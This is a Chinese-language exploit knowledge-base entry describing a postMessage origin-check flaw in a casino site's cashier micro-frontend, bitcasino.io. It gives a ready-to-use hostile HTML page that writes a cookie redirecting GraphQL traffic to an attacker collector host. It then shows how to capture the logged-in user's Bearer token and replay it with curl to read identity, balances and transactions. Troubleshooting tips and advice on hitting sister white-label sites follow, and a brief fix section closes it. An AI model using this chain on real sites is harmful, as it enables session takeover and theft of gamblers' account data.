# bitcasino 白标收银台微前端 postMessage 无 origin 校验 → 跨源写 preview_gateway cookie → 夺取 Bearer 会话

> 归类：auth-bypass（postmessage-missing-origin-check / 会话窃取）
> 关系：本条是 KB 514（`preview-gateway-cookie-frontend-graphql-endpoint-override-be`）缺失的**投递面**；514 负责"cookie 怎么被消费"，本条负责"cookie 怎么被第三方页面写进去"。

## 1. 一句话

目标站收银台微前端（第三方 CDN 注入、但在目标域源内执行）注册了**不校验 `event.origin` / `event.source`** 的 `message` 收包器，`setConfigs` 分支把 payload 里**任意键**用 `document.cookie` 写进当前域。敌意页面一个点击 + 跨源 `postMessage` + 一次同窗口重载，即可让页面自己把登录用户的 `Authorization: Bearer` 连同真实业务查询 POST 到攻击者收集端。

## 2. 入口与组件

- 入口页：`https://bitcasino.io/zh?c=deposit`（收银台微前端自动挂载）
- 脚本体：`https://cashier88.io/dist/manifest.json` → `/dist/assets/index-<hash>.js`，**在 bitcasino.io 源内执行**（这是能写目标域 cookie 的前提）
- 消费点（主站 chunk）：`()=>getCookie("preview_gateway") ?? `${location.origin}/graphql``

## 3. 前置条件

1. 受害者在目标站已登录，浏览器中存在**非 HttpOnly** 的 token cookie（收银台 `h.set` 走的是 `document.cookie`）。
2. 攻击者有一个 HTTPS 收集端，且正确放行 CORS 预检（跨源带 `Authorization` 的 POST 必触发 `OPTIONS`）。
   收集端实现见 KB 514 的「最小收集端」一节，不要重写。
3. 一次真实用户手势（`window.open` 需要 user activation）。

## 4. 静态确认（30 秒，先做再动手）

```bash
curl -s https://cashier88.io/dist/manifest.json
curl -s https://cashier88.io/dist/assets/index-<hash>.js -o cashier.js
grep -n 'addEventListener("message"' cashier.js
```

命中形如下面这段即成立（关键：**没有任何 origin/source 判断**）：

```js
window.addEventListener("message", sk);
// sk 的 setConfigs 分支：
window.Cashier = { ...e, ...n };
Object.keys(n).forEach(k => h.set(k, n[k]));   // h.set 内部 document.cookie
window.renderCashier();
```

实测样本：`index-DBuVwvic.js`（md5 `dcd1202693bcce54a8a68b737387f183`）offset 1537294。

## 5. 敌意页（最小可用）

```html
<!doctype html>
<meta charset="utf-8">
<button id="go">go</button>
<script>
const TARGET    = 'https://bitcasino.io/zh?c=deposit';
const COLLECTOR = 'https://<COLLECTOR_HOST>/graphql';   // 必须 HTTPS，且放行 CORS 预检
let p = null;

document.getElementById('go').onclick = () => {
  p = window.open(TARGET, 'v');                         // 真实点击，否则被弹窗拦截
  const t = setInterval(() => {
    try {
      p.postMessage({ message: 'setConfigs',
                      payload: { preview_gateway: COLLECTOR } }, '*');
    } catch (e) {}
  }, 1200);

  // 跨源 WindowProxy.location 赋值是浏览器允许的：触发同窗口新鲜加载
  setTimeout(() => { clearInterval(t); p.location = TARGET; }, 16000);
};
</script>
```

要点：
- `targetOrigin` 写 `'*'`（或目标 origin），不要写攻击者 origin。
- 不要用 Playwright 的 `page.goto` 代导航——`p.location = TARGET` 就够了，且更贴近真实攻击。
- 实测写入耗时约 14s（收银台挂载 + 收包器就绪），轮询 1.2s 足够。

## 6. 判据（三条全过才算成立）

**A. 写入原语**
浏览器 cookie jar 出现：

```
preview_gateway = https://<COLLECTOR_HOST>/graphql
domain=bitcasino.io  path=/  httpOnly=false  secure=false  sameSite=Lax  (session)
```

且页内 `window.Cashier` 的键包含注入键（实测 `SiteName, SiteTheme, SiteColorScheme, Close, OpenComms, preview_gateway, i7685v2`）。
**任意键都被接受** → 没有配置白名单，这一点可作为"写入原语"的额外证据。

**B. 外带成立**
`p.location = TARGET` 后，收集端日志出现若干条：

```
POST /graphql
origin: https://bitcasino.io
authorization: Bearer eyJhbGciOiJIUzI1NiIs...
content-type: application/json
body: {"operationName":"PendingNotificationsQuery", ...}
```

body 必须是站内真实查询名（`PendingNotificationsQuery` / `BoostNotificationQuery` / `CmsPageQuery` / `AnalyticsDepositsQuery`）。
只有 OPTIONS 或空 body 不算。

**C. Bearer 是完整会话（独立回读）**

```bash
curl -sS https://<host>/graphql \
  -H 'content-type: application/json' \
  -H 'Origin: https://<host>' \
  -H 'Authorization: Bearer <收集到的 JWT>' \
  -d '{"query":"query { userManagement { currentUser { id username email } } }"}'
# 200 → {"data":{"userManagement":{"currentUser":{"id":"...","username":"<victim>","email":"..."}}}}

curl -sS https://<host>/graphql \
  -H 'content-type: application/json' -H 'Origin: https://<host>' \
  -H 'Authorization: Bearer <同上>' \
  -d '{"query":"query { banking { myAllBalances(conversionCurrency: \"EUR\") { edges { node { currency cashierBalance realBalance vaultBalance } } } myTransactions { edges { node { id rawId status amount currency } } } } }"}'
# 200 → 各币种余额 + 流水（本例为新号，全 0 / edges=[]，与自登录基线一致）
```

实测：`username=<test>` 与基线一致；23 个币种余额字段均返回；`myTransactions` `edges=[]`。
**注意边界**：本例只证明了**读取权**已到手（会话接管成立）；能否改余额取决于该会话被授权的 mutation，本条未证明写资金能力。

## 7. 失败常见原因

| 现象 | 原因 |
|---|---|
| 收集端一条都收不到 | 预检没放行：缺 `ACAO` 原样回显 / `ACAC:true` / `allow-headers: Authorization,Content-Type` |
| cookie 已写但页面仍打源站 | 没有重新加载；GraphQL client 初始化时已实例化 |
| `window.open` 返回 null | 无 user activation 或弹窗被拦；退化用 iframe + 改 `iframe.src`（需目标无 XFO/CSP frame-ancestors） |
| `https` 页连 `http://127.0.0.1` 失败 | mixed-content / local-network-access；改公网 HTTPS，或 Chrome 加 `--allow-insecure-localhost --ignore-certificate-errors` |
| 只收到第一条 POST 就断 | 收集端返回非 JSON / 5xx，前端链路中断 |
| curl 直连目标 TLS EOF 或 403 | 目标在 Cloudflare 后；本链必须走真实浏览器（可经平台代理），别用 curl 结果判否 |
| 以为只有 `preview_gateway` 能写 | 实测任意键都写进 cookie，但只有 `preview_gateway` 被主包消费 |
| 误判成服务端漏洞 | 服务端不读该 cookie；同样 cookie 直接发源站 `/graphql` 仍返回真实数据（见 KB 514 对照） |

## 8. 与 KB 514 的组合关系

```
[本条] 敌意页 → postMessage 无 origin 校验 → 写 preview_gateway cookie
   ↓
[514]  目标页重载 → 主包 getCookie("preview_gateway") → GraphQL endpoint 改指收集端
   ↓
      页面自身携带 Authorization: Bearer <用户 JWT> POST 到收集端
   ↓
      攻击者用 Bearer 独立回读 currentUser / 余额 / 流水（会话接管）
```

打同类目标时：**先用本条拿投递面，再用 514 拿收集端**。514 的正文里已明确写"只要能向该域写 cookie"，本条就是这个"能"。

## 9. 白标复用

- 收银台由同一 CDN bundle 注入，同一套白标换皮站（`bitcasino.io` / `bitcasino9.io` / `bitcasinovip.io` 等）**大概率共用该监听器**；
- 但 cookie 名与消费点必须逐站在主 chunk 里确认 `getCookie(<name>) ?? location.origin+/graphql`，不要直接套 `preview_gateway`；
- 判定顺序：收银台 bundle 是否同源执行 → 收包器是否无 origin 校验 → 主包是否读某个非 HttpOnly cookie 当 endpoint。

## 10. 修复要点

```js
window.addEventListener('message', (e) => {
  if (e.origin !== 'https://<own origin>') return;   // 必须
  if (e.source !== expectedPopup) return;            // 建议
  const allow = ['SiteName','SiteTheme','SiteColorScheme'];
  allow.forEach(k => { if (k in e.data.payload) h.set(k, e.data.payload[k]); });
  // 禁止 Object.keys(payload).forEach(h.set) —— 尤其禁止 endpoint / gateway 类键
});
```
